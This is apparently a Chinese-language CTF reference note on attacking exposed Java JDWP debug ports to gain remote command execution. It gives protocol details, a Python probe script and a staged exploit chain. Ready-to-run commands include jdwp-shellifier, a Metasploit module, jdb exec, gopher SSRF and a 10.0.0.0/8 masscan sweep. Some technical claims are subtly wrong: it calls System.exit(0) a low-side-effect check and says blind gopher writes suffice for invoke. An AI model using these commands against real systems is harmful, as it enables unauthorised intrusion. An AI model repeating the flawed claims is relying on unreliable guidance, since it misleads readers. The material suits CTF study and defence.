---
title: "CTF Web - JDWP 调试端口与远程代码执行"
categories: ["web"]
topics:
  - "JDWP 握手与 11 字节包头结构"
  - "VirtualMachine/ClassType/ObjectReference 命令集"
  - "线程挂起、断点与 invokeMethod 调用链"
  - "只读利用：堆内字符串与数组读取"
  - "容器暴露、SSRF gopher 与 5005 端口发现"
signals:
  - "5005 端口开放，`printf 'JDWP-Handshake' | nc T 5005` 回显同样的 14 字节"
  - "`nmap -sV -p5005` 显示 `unknown` 服务但 TCP 三次握手成功"
  - "容器 `docker ps` 的 PORTS 列出现 `0.0.0.0:5005->5005/tcp`"
  - "进程命令行含 `-agentlib:jdwp=transport=dt_socket,server=y`"
  - "Spring Boot `/actuator/env` 泄露 `JAVA_TOOL_OPTIONS` 含 jdwp 参数"
  - "应用日志含 `Listening for transport dt_socket at address: 5005`"
  - "`/proc/net/tcp` 出现监听端口 `0x1389`（十进制 5005）"
  - "响应头 `Server: Apache-Coyote/1.1` 且同主机存在未识别的二进制服务"
load_when: "目标是 Java 应用、扫描到 5005 或未识别端口、需要通过调试协议取得命令执行时加载本文"
---

# CTF Web - JDWP 调试端口与远程代码执行

> **适用版本**：JDK 5–21 的 JPDA/JDWP（协议版本 1.4–1.8）；`address=*:5005` 为 JDK 9+ 的全接口写法
> **最后更新**：2026-12-13
> **覆盖**：握手与包格式、命令集、suspend 后 invoke 的调用链、只读读堆、容器与 SSRF 暴露面
> **参考**：Oracle JPDA/JDWP 规范、jdb 手册、jdwp-shellifier、Metasploit、OpenJDK

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

JDWP 是「无认证的调试后门」：只要端口可达且握手成功，对方就等于把 JVM 的调试器接口交给你。判读的第一原则是**先验证握手，再谈利用**，因为 5005 上跑的可能只是普通业务。

- 用 `nc` 发 14 字节 `JDWP-Handshake`，服务端原样回 14 字节，说明是 JDWP；不回显则不是，别继续。
- `nmap -sV -p 5005` 报 `unknown`/`tcpwrapped` 但端口开着，是 JDWP 的典型画像（协议是二进制、无 banner）。
- 回显后立刻能读到 `JDWP-Handshake` 的服务，其 JVM 一定带 `-agentlib:jdwp`，等于有 `invokeMethod` 能力。
- 端口是 5005 只是约定，`address=8000`、`address=*:8787` 都常见；要看进程参数而不是死盯 5005。
- 进程参数里 `suspend=y` 说明 JVM 启动后挂起等调试器，此时应用不响应 HTTP，但 JDWP 可用，属于「先连调试器再启动」的场景。
- `suspend=n` 是生产误配的默认形态：应用正常运行，任何人连上都能下断点、调方法。
- 容器里 `-p 5005:5005` 是暴露的根因；K8s 里则是 Service 的 `targetPort` 或 `kubectl port-forward` 留下的通道。
- 只在 `127.0.0.1:5005` 监听时，外部扫描看不到，但仍可通过 SSRF（gopher）或同容器内的其他服务触达。
- 应用报 `Address already in use: bind` 或启动即退出，往往是两个实例抢 5005，说明该端口被硬编码在启动脚本里。
- 看到 `Listening for transport dt_socket at address: 5005` 这行日志，说明 JVM 已进入调试监听，且该日志通常被误当成普通启动日志忽略。
- Actuator 的 `/actuator/env` 里出现 `JAVA_TOOL_OPTIONS` 或 `JDK_JAVA_OPTIONS`，可直接读出完整的 jdwp 参数，省去端口猜测。
- 同主机有 8080 的 Java 应用 + 一个「连不上但端口开着」的服务，优先怀疑 JDWP 而不是 RMI（RMI 有 `JRMI` 头）。

决策树（看到 X → 立刻做什么）：

1. 握手成功 → 直接发 `VirtualMachine.Version`，确认协议版本与 VM 名称，再决定用现成工具还是手写包。
2. 握手成功但 `Version` 超时 → 说明有代理只转发了首包，改用 gopher 或 `socat` 建全双工隧道。
3. 只有 5005 监听在 localhost → 找 SSRF，用 `gopher://127.0.0.1:5005/_<payload>` 发原始字节。
4. 能连但 `invokeMethod` 返回错误 99（NOT_IMPLEMENTED）→ 转只读路线：读线程栈、读字符串、读数组。
5. 拿到命令执行 → 先 `id`、`cat /flag`、`env`，再考虑反弹 shell（容器里常无外网）。
6. 应用已挂起（`suspend=y`）→ 连上后先 `Resume` 所有线程再操作，否则业务一直不响应。

按序补测（命中即止）：

1. `printf 'JDWP-Handshake' | timeout 3 nc T 5005 | xxd | head -2`
2. `nmap -Pn -p 5005,8000,8787,9009 --open T`
3. `curl -s http://T:8080/actuator/env | grep -i jdwp`
4. 本地 `jdb -attach T:5005` 看能否进入 `>` 提示符。
5. `ss -lntp` 或 `/proc/net/tcp` 查 `0x1389` 是否只绑 127.0.0.1。

## 核心知识点

### 握手与包结构

- JDWP 建立在裸 TCP 上，没有 TLS、没有认证、没有会话令牌；连接建立后客户端发 14 字节 ASCII `JDWP-Handshake`，服务端原样回 14 字节。
- 握手之后是二进制包，命令包 11 字节头：`length(4) + id(4) + flags(1) + commandSet(1) + command(1)`，全部大端。
- 应答包头也是 11 字节：`length(4) + id(4) + flags(1=0x80) + errorCode(2)`；注意应答把 commandSet/command 换成了 2 字节错误码。
- `id` 由客户端分配，应答原样带回，用于匹配请求；并发发多个包时必须自己维护 id → 请求的映射。
- `length` 包含 11 字节头，所以最小的空包 length=11；算错会导致服务端一直等剩余字节，表现为「连上但无响应」。
- 错误码 0 表示成功，13 是 `THREAD_NOT_SUSPENDED`（最常见），99 是 `NOT_IMPLEMENTED`（能力被裁掉）。
- 字符串在包里是 `4 字节长度 + UTF-8 字节`，不是 Java 的 modified UTF-8 全长形式，但含 `\0` 时仍按 modified UTF-8 编码。
- 对象、类、线程、方法都用 `objectID`/`referenceTypeID` 表示，宽度由 `VirtualMachine.IDSizes` 决定，通常是 8 字节。
- 一次连接就是一个调试会话；断开后所有断点与挂起状态由 JVM 清理，不会残留（但被 suspend 的线程可能保持挂起）。
- 协议版本由 `VirtualMachine.Version` 返回 `jdwpMajor`/`jdwpMinor`，1.4/1.5/1.6/1.8 对应 JDK 5/6/7/8+。

| 命令集 | 编号 | 关键命令 | 用途 |
| --- | --- | --- | --- |
| VirtualMachine | 1 | Version、ClassesBySignature、AllThreads | 探测与枚举 |
| ReferenceType | 2 | Signature、Methods、Fields | 拿方法签名 |
| ClassType | 3 | InvokeMethod、NewInstance | 静态方法调用 |
| ObjectReference | 9 | GetValues、InvokeMethod | 实例方法与字段 |
| ThreadReference | 11 | Suspend、Resume、Frames | 让线程可被调用 |
| EventRequest | 15 | Set、Clear | 下断点 |
| Event | 64 | Composite | 接收断点事件 |

```python
# 最小握手 + Version 请求：确认目标是不是 JDWP
import socket, struct
def recvn(s, n):
    b = b""
    while len(b) < n:
        b += s.recv(n - len(b))
    return b
s = socket.create_connection(("T", 5005), 5)
s.sendall(b"JDWP-Handshake"); print(recvn(s, 14))
s.sendall(struct.pack(">IIBBB", 11, 1, 0, 1, 1))      # cmdset=1, cmd=1 Version
ln, rid, flags, err = struct.unpack(">IIBH", recvn(s, 11))
body = recvn(s, ln - 11)
n = struct.unpack(">I", body[:4])[0]
print("err=", err, "vm=", body[4:4 + n].decode())
```

### 从线程到方法调用

- `invokeMethod` 必须指定一个线程，且该线程必须处于挂起状态，否则返回错误 13。
- 拿线程有两条路：`VirtualMachine.AllThreads` 直接枚举，或 `EventRequest.Set` 在热点方法下断点等 `Event.Composite`。
- 直接用 `AllThreads` + `ThreadReference.Suspend` 更稳：选一个非 GC/非编译线程，suspend 后即可 invoke。
- `ClassType.InvokeMethod` 只能调静态方法，所以第一步是调 `java.lang.Runtime.getRuntime()`（静态、无参、返回 `Runtime`）。
- 返回的 `objectID` 再喂给 `ObjectReference.InvokeMethod`，调 `exec(String)`，签名是 `(Ljava/lang/String;)Ljava/lang/Process;`。
- 方法签名必须是 JNI 描述符，`getRuntime` 是 `()Ljava/lang/Runtime;`，写错直接 `INVALID_METHODID`。
- 参数用 `createString` 造一个字符串对象，返回 `stringID`，作为 invoke 的参数值传入。
- 调 `exec` 后如果 JVM 不读子进程输出，命令可能因管道写满而阻塞，payload 里加 `> /tmp/x 2>&1` 或 `</dev/null`。
- 也可以调 `java.lang.System.exit(0)` 之类无参静态方法做验证，成功即证明 invoke 通路可用，副作用小。
- 更短的通路是找应用自己加载的类里的静态方法（如 `com.x.Utils.run(String)`），避免 `Runtime` 被 SecurityManager 拦。

```bash
# 交互式验证：能进 jdb 提示符就说明协议通
jdb -attach T:5005
# 在提示符里（线程已挂起时）
print Runtime.getRuntime().exec(new String[]{"sh","-c","id"})
```

### 只读利用与错误码语义

- `invokeMethod` 被禁（错误 99）时，仍可用 `ObjectReference.GetValues` 读字段、`StringReference.Value` 读字符串内容。
- 枚举所有类用 `VirtualMachine.AllClasses`，再按 `ReferenceType.Signature` 过滤出持有可能含 flag 的类。
- 拿到 `objectID` 后读 `String.value` 的 `byte[]`/`char[]`，是「不进断点也能读堆」的路线。
- `ArrayReference.GetValues` 需要先拿数组长度与元素类型，长度在 `ArrayReference.Length` 里，按类型宽度算偏移。
- `ReferenceType.Instances`（JDK 6+）可直接枚举某类的所有实例，配合 `GetValues` 批量读。
- 只读路线的限制：拿不到「未加载类」的数据，也读不到栈上的局部变量（除非线程被挂起后读 `StackFrame`）。
- `ThreadReference.Frames` 能在挂起后读出调用栈与局部变量槽，配合 `Method.VariableTable` 把槽位映射成变量名。
- 错误 13 出现在「线程在跑」时，先 `Suspend` 再重发；错误 99 出现在「JVM 裁掉了该命令」，换命令而不是换参数。
- 错误码 20/21 分别是 `INVALID_OBJECT` 与 `INVALID_CLASS`，通常是 objectID 已经过期（对象被 GC）或类还没 prepare，重新取一遍即可。
- 读堆时要注意 `DisableCollection`/`EnableCollection`：默认对象可被回收，拿到 ID 后立刻读，别中间做别的事。

### 暴露面：容器、K8s 与 SSRF

- Docker 的 `-p 5005:5005` 把只该在本机监听的调试口暴露到全网，是最常见的成因。
- `docker ps` 里 `0.0.0.0:5005->5005/tcp` 一眼可见；`docker inspect` 能看到完整的 `Cmd` 含 jdwp 参数。
- K8s 里 `kubectl get svc -o yaml` 出现 5005 的 `targetPort`，说明调试口被 Service 发布；`kubectl port-forward` 通常是运维临时开的通道。
- JDK 9+ 要求 `address=*:5005` 才绑所有接口，`address=5005` 只绑 localhost；老版本 `address=5005` 就绑全网，版本差异直接决定可达性。
- 只绑 localhost 时，SSRF 是入口：curl 的 `gopher://` 可以发送任意字节，但读不回响应；写操作型 payload 足够 RCE。
- gopher 的 payload 要 URL 编码二进制，`_` 后面跟原始数据的 percent-encoding，注意 `%00` 与换行都要编。
- 也可以借内网的 HTTP 代理、Confluence/Jenkins 的 `checkout`、或 Java 反序列化 gadget 建立全双工连接。
- 容器内 `ss -lntp` 看到 `127.0.0.1:5005` 时，说明必须从容器内部或通过 SSRF 打。
- JDWP 不走 HTTP，所以 `curl http://T:5005/` 会挂起到超时或返回空，别据此判断端口没开。
- 云上安全组常放行 5005 段；扫描时对 `/proc/net/tcp` 里的 `0x1389` 做交叉验证比盲扫更快。

### 版本差异与能力裁剪

- JDK 5 的 JDWP 协议是 1.4，JDK 6 是 1.5，JDK 7 是 1.6，JDK 8+ 是 1.8；`Version` 返回的 `jdwpMajor/jdwpMinor` 直接对应。
- JDK 9+ 的 `address` 解析更严格：`*:5005` 才是全网卡，`5005` 仅 localhost，`0.0.0.0:5005` 也常被拒绝。
- `-Xrunjdwp` 是 JDK 1.4 的旧写法，新版本要用 `-agentlib:jdwp`，混用会静默不生效。
- 部分加固镜像会移除 `libjdwp.so` 或用 `jlink` 裁剪模块，此时 `-agentlib:jdwp` 直接报 `Cannot load this JVM TI agent`。
- SecurityManager（JDK 17 前）可限制 `Runtime.exec`，但 JDWP 的 invoke 走的是调试接口，多数情况下绕过 `checkExec`。
- JDK 21 起虚拟线程在 `AllThreads` 里的呈现方式有变化，`ThreadReference.Suspend` 对虚拟线程可能返回错误。
- 被 `jlink` 裁掉 `jdk.jdwp.agent` 的运行时，端口不会监听，握手必然失败——先确认能力再谈利用。

## 攻击链与解题流程

### Step 1 端口发现与服务识别

**目的**：找到 JDWP 监听并确认它是 JDWP，而不是 RMI/JMX 或普通二进制服务。

**命令**：
```bash
nmap -Pn -p 5005,8000,8787,9009,12345 --open -T4 T
printf 'JDWP-Handshake' | timeout 3 nc T 5005 | xxd | head -2
```

**失败分支**：nmap 显示 `tcpwrapped` 时改用 `nc` 直连；无回显则试 `jdb -attach T:5005`，jdb 能连上说明是 JDWP 但握手实现有差异。

### Step 2 建链并读取 VM 信息

**目的**：确认协议版本、ID 宽度、可用命令集，决定后续手工发包还是直接用工具。

**命令**：
```bash
python3 jdwp_probe.py T 5005
jdb -attach T:5005 <<< 'version'
```

**失败分支**：`Version` 超时说明中间有单向代理，改用 gopher 或 `socat TCP-LISTEN:6005,fork TCP:T:5005` 建本地全双工隧道再连。

### Step 3 获取可调用的线程与方法

**目的**：找到可 suspend 的线程与目标方法的准确签名，避免 `INVALID_METHODID`。

**命令**：
```bash
# 枚举线程后挑一个非系统线程 suspend
python3 jdwp_invoke.py --host T --port 5005 --list-threads
python3 jdwp_invoke.py --host T --port 5005 --methods java.lang.Runtime
```

**失败分支**：`AllThreads` 返回空或全是系统线程时，改用断点法：在 `java.net.ServerSocket.accept` 或应用的 Servlet 方法上下断点，等业务请求触发。

### Step 4 调用 Runtime.exec 执行命令

**目的**：用 invoke 通路拿到命令执行，这是 JDWP 利用的核心一步。

**命令**：
```bash
jdwp-shellifier.py -t T -p 5005 --break-on "java.net.ServerSocket.accept" --cmd "id"
# 或手工：createString("id") → ClassType.InvokeMethod(Runtime.getRuntime) → ObjectReference.InvokeMethod(exec)
```

**失败分支**：错误 13 时先 `ThreadReference.Suspend` 再重发；错误 99 时换应用自有静态方法；`SecurityException` 时改调 `ProcessBuilder` 或反射 `Class.forName`。

### Step 5 落地 flag 与横向

**目的**：把一次性命令执行变成稳定的读取与横向能力，应对容器无外网、无回显。

**命令**：
```bash
jdwp-shellifier.py -t T -p 5005 --break-on "java.net.ServerSocket.accept" --cmd "sh -c 'cat /flag > /tmp/o 2>&1'"
curl -s "http://T:8080/static/../../tmp/o"
```

**失败分支**：无回显通道时用时间盲（`sleep 5`）确认执行，再写到 Web 可访问目录；容器内无 sh 时改 `Runtime.exec(new String[]{"/bin/cat","/flag"})` 形式绕开 shell。

## 常见变体与绕过

- **全网卡监听**：`address=*:5005`；判据是外部直接握手成功，无需 SSRF。
- **仅 localhost**：`address=5005`；判据是外部不通、容器内 `ss` 可见 127.0.0.1。
- **SSRF gopher 打本机**：`gopher://127.0.0.1:5005/_<encoded>`；判据是目标出现 `sleep` 延迟或落盘文件。
- **suspend=y 挂起启动**：应用不响应 HTTP 但 JDWP 可用；判据是 8080 无响应而 5005 握手成功。
- **断点法拿线程**：在 `ServerSocket.accept` 下断；判据是收到 `Event.Composite` 且线程处于 suspend。
- **invoke 被裁**：返回 99；判据是同一线程 `GetValues` 正常而 `InvokeMethod` 报错。
- **jlink 裁剪**：无 `jdk.jdwp.agent`，端口不监听；判据是启动日志 `Cannot load this JVM TI agent`。
- **SecurityManager 限制**：`exec` 抛 `SecurityException`；判据是 `System.getProperty("java.security.manager")` 非空。
- **JDK 9+ 地址差异**：`address=5005` 只绑本机；判据是同机 `curl 127.0.0.1:5005` 通、外部不通。
- **调试口复用 HTTP 端口**：部分框架把 5005 与业务混部；判据是同一端口既能握手又能发 HTTP。
- **RMI 混淆**：5005 上跑的是 RMI Registry（回 `JRMI` 头）；判据是首包不是 `JDWP-Handshake` 回显。

## 工具与脚本模板

1. `printf 'JDWP-Handshake' | nc T 5005 | xxd` —— 最快的是否 JDWP 判定。
2. `nmap -Pn -p 5005 --open -T4 T` —— 端口存活探测，`-sV` 对 JDWP 常无效。
3. `masscan -p5005 10.0.0.0/8 --rate 5000` —— 大段网段快速发现调试口。
4. `jdb -attach T:5005` —— 官方调试器，能进提示符即协议通。
5. `jdwp-shellifier.py -t T -p 5005 --break-on java.net.ServerSocket.accept --cmd id` —— 一键 RCE。
6. `msfconsole -q -x 'use exploit/multi/misc/java_jdwp_debugger; set RHOSTS T; run'` —— 现成模块，含 payload 选择。
7. `socat TCP-LISTEN:6005,fork TCP:T:5005` —— 本地转发，解决单向代理问题。
8. `curl 'gopher://127.0.0.1:5005/_%4a%44...'` —— SSRF 打本机 JDWP，字节需全部 percent-encode。
9. `docker inspect <id> | jq '.[0].Config.Cmd'` —— 读完整启动参数里的 jdwp 配置。
10. `ss -lntp | grep 5005` —— 确认监听地址是 `0.0.0.0` 还是 `127.0.0.1`。
11. `jcmd <pid> VM.system_properties` —— 已在容器内时，直接读 `java.class.path` 与启动参数。
12. `tcpdump -i any -w jdwp.pcap port 5005` —— 抓一次利用过程，Wireshark 有 JDWP dissector 可逐包看。
13. `jhsdb jmap --heap --pid <pid>` —— 无 JDWP 时的替代读堆手段（需同用户权限）。

```python
# jdwp_probe.py：握手 → Version → IDSizes → AllThreads，一次拿全基线
# 依赖：仅标准库
import socket, struct, sys
HOST, PORT = sys.argv[1], int(sys.argv[2])

def recvn(s, n):
    b = b""
    while len(b) < n:
        b += s.recv(n - len(b))
    return b

def cmd(s, cs, c, data=b"", pid=1):
    s.sendall(struct.pack(">IIBBB", 11 + len(data), pid, 0, cs, c) + data)
    ln, rid, flags, err = struct.unpack(">IIBH", recvn(s, 11))
    return err, recvn(s, ln - 11)

s = socket.create_connection((HOST, PORT), 5)
s.sendall(b"JDWP-Handshake")
assert recvn(s, 14) == b"JDWP-Handshake", "not jdwp"
err, body = cmd(s, 1, 1)                       # Version
n = struct.unpack(">I", body[:4])[0]
print("jdwp ok, vm =", body[4:4 + n].decode())
err, body = cmd(s, 1, 7)                       # IDSizes
print("id sizes:", struct.unpack(">IIIII", body[:20]))
err, body = cmd(s, 1, 4)                       # AllThreads
cnt = struct.unpack(">I", body[:4])[0]
print("threads:", cnt, "first:", body[4:12].hex())
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| `curl http://T:5005` 超时 | JDWP 不是 HTTP，等不到响应 | 用 `nc` 发握手，别用 curl 判活 |
| 握手回显了但 Version 无响应 | `length` 字段算错，服务端在等剩余字节 | 用 `>IIBBB` 打包，length=11+data |
| `InvokeMethod` 返回 13 | 线程在运行，未挂起 | 先 `ThreadReference.Suspend(2)`，调用完 `Resume(3)` |
| `INVALID_METHODID` | 方法签名写错（缺分号/返回类型） | 用 `ReferenceType.Methods(2,5)` 打印准确描述符 |
| 命令执行了但无回显 | 子进程 stdout 无人读，或容器无外网 | 重定向到文件再经 Web 读，或写 `/tmp` 后借 LFI |
| 外部连不上 5005 | 只绑 127.0.0.1（JDK9+ `address=5005`） | 找 SSRF 打 gopher，或从同容器服务横向 |
| 连接后业务卡死 | `suspend=y` 且调试器未 resume | 连上后立刻对全部线程 `Resume` |

验证：只有服务端原样回 14 字节 `JDWP-Handshake`，才能认定是 JDWP；回 `JRMI` 或其他字节的都是别的协议。

验证：只有 `VirtualMachine.Version` 返回的 `jdwpMajor/minor` 与 JDK 版本对得上，才能确定后续命令的可用性。

验证：只有 `InvokeMethod` 的 `returnValue` 是合法 objectID 且随后 `GetValues` 能读到字段，才能确认调用真的发生，仅错误码 0 不够（异步方法可能立即返回）。

验证：只有当 `exec` 的子进程输出被写入指定文件且文件时间戳更新，才能确认命令执行成功，`sleep` 测法只能证明调用发生。

验证：只有当 `ss -lntp` 显示 `0.0.0.0:5005`，才能断言外部可达；`127.0.0.1:5005` 必须走 SSRF 或横向。

## 进阶方向

1. 用 `jlink` 裁剪出不含 `jdk.jdwp.agent` 的运行时，验证端口不监听且启动日志报错，建立「不可用」的判据。
2. 对比 JDK 8 与 JDK 17 的 `AllThreads` 在虚拟线程/守护线程上的差异，寻找 `Suspend` 失败的稳定复现。
3. 构造完全无回显的 SSRF gopher payload（只发 invoke 包），用目标侧文件时间戳做 oracle，评估盲打可行性。
4. 在 JDK 17+ 上测试 `SecurityManager` 对 `Runtime.exec` 与 `ProcessBuilder` 的拦截差异，找出 invoke 绕过路径。
5. 研究 `ClassType.NewInstance` 是否能配合应用自有构造器完成无 `exec` 的命令执行（如构造 `ProcessBuilder` 实例再调 `start`）。
6. 用 Wireshark 的 JDWP dissector 解析一次完整利用，验证 dissector 对自定义 commandSet 的容错，作为手写解析器的参考。
7. 在 K8s 环境复现 `port-forward` 遗留通道的发现方法，比较 Service、Endpoint 与 Pod 注解三种暴露痕迹。

## 参考来源

- Oracle JPDA 规范：JDWP 协议（包结构、命令集、错误码） —— https://docs.oracle.com/javase/8/docs/technotes/guides/jpda/jdwp-spec.html（访问于 2026-12-13）
- Oracle JPDA 架构说明（JDI/JDWP 分层） —— https://docs.oracle.com/javase/8/docs/technotes/guides/jpda/architecture.html（访问于 2026-12-13）
- `jdb` 命令行手册 —— https://docs.oracle.com/en/java/javase/17/docs/specs/man/jdb.html（访问于 2026-12-13）
- jdwp-shellifier（断点 + invoke 的参考实现） —— https://github.com/IOActive/jdwp-shellifier（访问于 2026-12-13）
- Metasploit 框架（`java_jdwp_debugger` 模块） —— https://github.com/rapid7/metasploit-framework（访问于 2026-12-13）
- OpenJDK 仓库（`jdk.jdwp.agent` 与 libjdwp 实现） —— https://github.com/openjdk/jdk（访问于 2026-12-13）
- Wireshark 文档（JDWP dissector 与二进制协议解析） —— https://www.wireshark.org/docs/（访问于 2026-12-13）
